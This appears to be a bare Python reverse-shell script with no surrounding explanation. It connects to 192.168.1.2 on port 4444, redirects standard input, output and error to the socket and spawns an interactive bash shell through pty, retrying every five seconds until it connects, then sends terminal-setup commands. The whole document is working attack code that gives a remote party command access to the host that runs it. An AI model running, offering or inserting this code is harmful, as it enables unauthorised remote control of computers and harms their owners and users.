import socket,os,pty,time
while True:
 try:
  s=socket.socket();s.connect(("192.168.1.2",4444))
  [os.dup2(s.fileno(),f) for f in (0,1,2)]
  pty.spawn("/bin/bash")
  s.send(b"stty raw -echo; clear\n")
  s.send(b"export PS1=\n")
 except: time.sleep(5)